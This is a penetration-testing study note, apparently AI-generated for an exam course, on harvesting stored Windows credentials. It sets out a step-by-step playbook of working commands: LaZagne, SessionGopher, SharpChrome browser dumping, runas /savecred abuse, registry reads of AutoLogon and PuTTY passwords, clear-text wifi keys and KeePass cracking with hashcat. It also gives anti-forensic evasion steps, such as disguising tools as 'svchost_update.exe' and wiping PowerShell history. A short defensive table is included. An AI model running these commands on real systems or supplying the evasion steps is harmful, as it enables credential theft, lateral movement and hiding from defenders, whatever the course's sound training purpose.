# 

> [!TLDR]
> **WHEN:** Basic file searches yield no results, but you suspect credentials are cached in applications, the registry, or OS features.
>
> **FLOW:** ENUMERATE CONTEXT → AUTOMATED EXTRACTION (LaZagne/SessionGopher) → TARGETED REGISTRY/BROWSER DUMP → CRACK/VALIDATE
>
> **PRIMARY CHECKS:** `cmdkey /list`, `SharpChrome`, `SessionGopher`, `reg query Winlogon`, `netsh wlan`
>
> **GOAL:** Extract cached or stored credentials from browsers, password managers, RDP sessions, and the registry to enable lateral movement or privilege escalation.

---

## 🎯 OBJECTIVE

Systematically harvest credentials stored by user convenience features and third-party applications. By targeting specific artifacts (like Chrome's `Login Data`, WinSCP registry keys, or AutoLogon values), you can bypass the need for active cracking or phishing.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# LaZagne (Comprehensive application harvesting)
.\LaZagne.exe all -vv
.\LaZagne.exe sysadmin -vv   # WinSCP, PuTTY, FileZilla
.\LaZagne.exe browsers -vv   # Chrome, Firefox, Edge

# SessionGopher (Remote access tool artifacts)
Import-Module .\SessionGopher.ps1
Invoke-SessionGopher -Target localhost
```

## Manual

### OS & Registry Checks

```cmd
# List cached Windows credentials (RDP, SMB)
cmdkey /list

# Check Windows AutoLogon
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

# List saved WiFi profiles
netsh wlan show profile
```

> [!CHECK]  
> **Look for:**
> - `AutoAdminLogon` set to `1` with a `DefaultPassword`.
> - `TERMSRV/` entries in `cmdkey`.
> - Proxy credentials stored in PuTTY registry keys.
> - `.kdbx` (KeePass) files in user directories.

---

# 🧭 02 — DECISION TREE

```text
                     NEED CREDENTIALS
                          │
                          ▼
                 Check Cached OS Creds?
                 (cmdkey /list)
                          │
                         YES
                          │
                          ▼
                 Use runas /savecred
                          │
                         FAIL
                          │
                          ▼
                 Run Automated Tools
                 (LaZagne / SessionGopher)
                          │
                          ▼
                 Found App-Specific Creds?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Validate Creds  Check Registry Manually
                    │         (AutoLogon, PuTTY Proxy)
                    │           │
                   FAIL         ▼
                    │      Found KeePass (.kdbx)?
                    │           │
                    ▼          YES
              Target Browsers   │
              (SharpChrome)     ▼
                    │      keepass2john → Hashcat
                    ▼           │
                 Validate       ▼
                          Validate
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Cached Credentials & Runas

> [!WHEN]  
> `cmdkey /list` shows saved credentials for a target (e.g., `TERMSRV/SQL01`).

### EXPLOIT
```cmd
# Execute a command as the saved user (triggers automatic auth)
runas /savecred /user:inlanefreight\bob "cmd.exe /c whoami > C:\temp\out.txt"

# Or simply initiate an RDP session; it will auto-fill the credentials
mstsc /v:SQL01
```

---

## Attack Vector 2 — Browser Credential Extraction

> [!WHEN]  
> The user has saved passwords in Chrome, Edge, or Firefox.

### EXPLOIT
```powershell
# SharpChrome (Extracts and decrypts Chrome logins)
.\SharpChrome.exe logins /unprotect

# Look for output matching target infrastructure:
# signon_realm: https://vc01.inlanefreight.local/
# username: bob@inlanefreight.local
# password: Welcome1
```
> [!WARNING]  
> Requires execution in the context of the user who saved the passwords.

---

## Attack Vector 3 — Registry Artifact Hunting

> [!WHEN]  
> Automated tools are blocked, or you need to manually verify specific application configs.

### EXPLOIT
```cmd
# 1. Windows AutoLogon (Cleartext)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword

# 2. PuTTY Proxy Credentials (Cleartext)
reg query "HKCU\SOFTWARE\SimonTatham\PuTTY\Sessions\kali%20ssh" /v ProxyPassword

# 3. WinSCP Sessions (Requires decoding, but LaZagne does this automatically)
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s
```

---

## Attack Vector 4 — WiFi Password Extraction

> [!WHEN]  
> Target is a laptop or workstation with saved wireless profiles (useful for lateral movement to internal IoT/Corp networks).

### EXPLOIT
```cmd
# 1. List profiles
netsh wlan show profile

# 2. Extract cleartext key
netsh wlan show profile "ilfreight_corp" key=clear

# Look for "Key Content" under Security Settings
```

---

## Attack Vector 5 — Password Manager Cracking (KeePass)

> [!WHEN]  
> You locate a `.kdbx` file (e.g., `ILFREIGHT_Help_Desk.kdbx`).

### EXPLOIT
```bash
# 1. Extract hash on attack machine
python2.7 keepass2john.py ILFREIGHT_Help_Desk.kdbx > keepass.hash

# 2. Crack with Hashcat (Mode 13400)
hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt
```

---

# 🧪 04 — VERIFICATION

After extraction:

```cmd
# Test Runas
runas /user:domain\user cmd.exe

# Test extracted browser/app credentials manually via RDP, SSH, or Web Login
```

> [!SUCCESS]  
> Command executes as the target user, or web/RDP login is successful.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Credential harvesting tools are heavily signatured by EDR. Obfuscate and clean up.

### Action
```cmd
# Rename tools before execution
ren SharpChrome.exe svchost_update.exe

# Delete dropped binaries and output files
del C:\temp\svchost_update.exe
del C:\temp\lazagne_results.txt

# Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
ADVANCED CREDENTIAL THEFT
│
├── OS Cache: cmdkey /list → runas /savecred
├── Browsers: SharpChrome /unprotect
├── Admin Tools: SessionGopher / LaZagne sysadmin
├── Registry: AutoLogon, PuTTY Proxy
├── Network: netsh wlan show profile <name> key=clear
└── Password Managers: keepass2john → Hashcat (13400)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|List Cached Creds|`cmdkey /list`|
|Runas Saved|`runas /savecred /user:DOMAIN\user "cmd"`|
|Chrome Dump|`.\SharpChrome.exe logins /unprotect`|
|LaZagne All|`.\LaZagne.exe all -vv`|
|SessionGopher|`Invoke-SessionGopher -Target localhost`|
|AutoLogon Check|`reg query "HKLM\...\Winlogon" /v DefaultPassword`|
|WiFi Password|`netsh wlan show profile "SSID" key=clear`|
|KeePass Crack|`hashcat -m 13400 hash.txt rockyou.txt`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Browser Dumping|Process access to `Login Data` / `Local State`|Deploy Chrome Enterprise policies; EDR process monitoring|
|LaZagne/SessionGopher|Known tool signatures / PowerShell script block logging|AppLocker/WDAC; AMSI integration|
|Registry Queries|Event ID 4663 on `Winlogon` or `PuTTY` keys|Audit sensitive registry paths|
|KeePass Cracking|N/A (Offline)|Enforce strong master passwords; YubiKey integration|
|Runas /savecred|Event ID 4688 with `/savecred` flag|Disable "Save credentials" via GPO|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Convenience is the enemy of security.** Features like AutoLogon, saved RDP credentials, and browser password managers are designed to make life easier for the user, which inherently makes life easier for the attacker. Always check the registry and `cmdkey` before resorting to noisy brute force.

> [!TLDR]  
> **1. cmdkey → 2. LaZagne/SessionGopher → 3. SharpChrome → 4. Registry (AutoLogon/PuTTY) → 5. Validate.**

---

This completes the **Credential Hunting** sub-section! 

Would you like to proceed to **03_Active_Directory_Enumeration** (e.g., BloodHound, LDAP, Kerberoasting), or move to another specific topic?